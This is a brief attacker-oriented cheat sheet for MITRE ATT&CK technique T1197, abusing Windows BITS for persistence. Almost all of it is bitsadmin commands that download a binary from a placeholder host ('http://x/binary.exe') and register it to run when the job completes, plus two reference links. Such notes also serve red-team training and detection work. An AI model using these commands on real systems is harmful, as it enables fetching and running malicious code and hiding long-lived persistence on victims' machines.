# T1197: BITS Persistence



- Abuse BITS to download, execute malicious code
- Allow persistence by creating a long standing job or invoking a program when a job completes or errors 



```
bitsadmin /transfer job /download /priority high [downloadlink] [download location]
```

```
bitsadmin /create persistence
bitsadmin /addfile persistence "http://x/binary.exe" "C:\location\binary.exe"
bitsadmin /SetNotifyCmdLine persistence C:\location\binary.exe NULL
bitsadmin /resume persistence

```

### Resources

<https://mgreen27.github.io/posts/2018/02/18/Sharing_my_BITS.html>

<https://www.secureworks.com/blog/malware-lingers-with-bits>

